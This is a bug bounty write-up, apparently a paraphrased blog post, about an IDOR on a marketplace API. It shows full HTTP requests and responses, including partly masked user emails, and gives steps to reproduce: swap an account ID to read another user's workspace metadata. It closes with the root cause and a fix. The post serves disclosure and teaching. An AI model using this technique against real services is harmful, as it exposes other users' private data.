---
title: IDOR Allows Cross Account Workspace Metadata Disclosure
tags:
- Cybersecurity
- Security
- Bug Bounty
- IDOR
- Broken Access Control
- Pentesting
published: '2026-11-04'
free: true
author: v01d19
freedium_url: https://freedium-mirror.cfd/
---

# IDOR Allows Cross Account Workspace Metadata Disclosure

*Published Nov 4, 2026 · Free: Yes*

> Notes in my own words, following the structure of the original article. Read the source for the author's full write-up. Screenshot content (requests/responses, report email) is converted to text below.

A simple IDOR found in an external bug bounty program, allowing any account's metadata to be viewed.

### Recon Phase

Standard first step: pull JS files and search them for secrets, endpoints, and anything else useful to map the target — focused here specifically on Broken Access Control, not injection. A lot of endpoints turned up and got tested for IDOR with no luck, until this one appeared — never seen before in HTTP history or triggered by any normal application function:

```http
GET /marketplace/users/{user_id}/accounts/{account_id}/workspaces
```

### Testing Phase

To get a usable `account_id`, the simplest path was clicking around the app and looking for an endpoint in HTTP history starting with `marketplace/users/{user_id}`. One turned up:

```http
GET /marketplace/users/{user_id}/workspaces/{workspace_id}/payments/customer
```

Trimming that down to:

```http
/marketplace/users/{user_id}/accounts/
```

...returned the account's own UUID.

Request/response pair (converted from screenshot):

```http
GET /marketplace/users/1034e5e7-e8b4-47ac-b4fa-7330168552c9/accounts HTTP/2
Host: <redacted>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/155.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://marketplace.cake.com/
App-Version: 1.172.0
Authorization: Bearer <redacted>
```

```http
HTTP/2 200 OK
Pragma: no-cache
Expires: 0
Request-Id: 33569a8a-cd38-466d-84ea-879a41c6cb82
Strict-Transport-Security: max-age=31536000 ; includeSubDomains
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
X-Xss-Protection: 0

{
  "data": [
    {
      "id": "70077a0-f1c1-4f42-b5fd-c6e29fdef368",
      "externalId": "6a9c6f3ce9cb385262d44043",
      "product": "...",
      "region": "global",
      "subdomain": null,
      "email": "amr.khaled...@gmail.com",
      "name": "zzzzzzz",
      "profileImageUrl": "https://avatar...com/defaults%2F2Z%2F38536%2F2026-03-25-20-08-44.ZZ.jpg",
      "createdDate": "2026-09-06T23:02:06.581603Z",
      "modifiedDate": "2026-09-06T23:02:06.581607Z"
    }
  ]
}
```

### Completing the Endpoint

Next, reassembling the full endpoint path to see what it returns:

```http
GET /marketplace/users/1034e5e7-e8b4-47ac-b4fa-7330168552c9/accounts/70077a0-f1c1-4f42-b5fd-c6e29fdef368/workspaces HTTP/2
Host: <redacted>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/155.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://marketplace.cake.com/
App-Version: 1.172.0
Authorization: Bearer <redacted>
```

```http
HTTP/2 200 OK
Pragma: no-cache
Request-Id: 3a17e339-c764-4012-9909-ee879129ec91
Strict-Transport-Security: max-age=31536000 ; includeSubDomains
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
X-Xss-Protection: 0

{
  "data": [
    {
      "id": "6a9c6f3be9cb385262d44042",
      "name": "\\u2000",
      "product": "...",
      "region": "global",
      "plan": "FREE",
      "adminEmails": [
        "amr.khaled......@gmail.com"
      ],
      "affectedInstallations": null,
      "settings": {
        "multiFactorEnabled": false
      },
      "onlyAdmin": true
    }
  ]
}
```

Trying to change the `user_id` to someone else's got a `403` — the user segment itself was protected. But changing just the **`account_id`** instead returned another user's metadata entirely:

```http
GET /marketplace/users/1034e5e7-e8b4-47ac-b4fa-7330168552c9/accounts/291fac-935b-425f-a663-fa9a13b21bf3/workspaces HTTP/2
Host: <redacted>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/155.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://marketplace.cake.com/
App-Version: 1.172.0
Authorization: Bearer <redacted>
```

```http
HTTP/2 200 OK
Pragma: no-cache
Request-Id: 8f06c7dd-8d9e-4dd6-b65d-bfa79da6f47f
Strict-Transport-Security: max-age=31536000 ; includeSubDomains
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
X-Xss-Protection: 0

{
  "data": [
    {
      "id": "6a85932f1031442b3fb04ad3",
      "name": "amr",
      "product": "...",
      "region": "GLOBAL",
      "plan": "FREE",
      "adminEmails": [
        "amrk...24@gmail.com"
      ],
      "affectedInstallations": null,
      "settings": {
        "multiFactorEnabled": false
      },
      "onlyAdmin": true
    }
  ]
}
```

And just like that — in 2026, a very simple IDOR like this still exists.

### Steps to Reproduce

- Log in using Account A.
- Generate normal traffic and spot this endpoint in HTTP history:
  ```text
  /marketplace/users/{user_id}/workspaces/{workspace_id}/payments/customer
  ```
- Trim it down to get your own account UUID:
  ```text
  /marketplace/users/{user_id}/accounts/
  ```
- Rebuild the full endpoint:
  ```text
  /marketplace/users/{user_id}/accounts/{account_id}/workspaces
  ```
- Swap `account_id` for User B's account ID.
- Observe that User B's metadata comes back in the response.

### The Issue

The endpoint lacks proper authorization checks to verify whether the requested account UUID actually belongs to the currently authenticated user's session.

### The Fix

Implement strict server-side authorization checks across all endpoints, verifying the authenticated user is explicitly authorized to access the requested resource ID before returning, editing, or deleting any data.
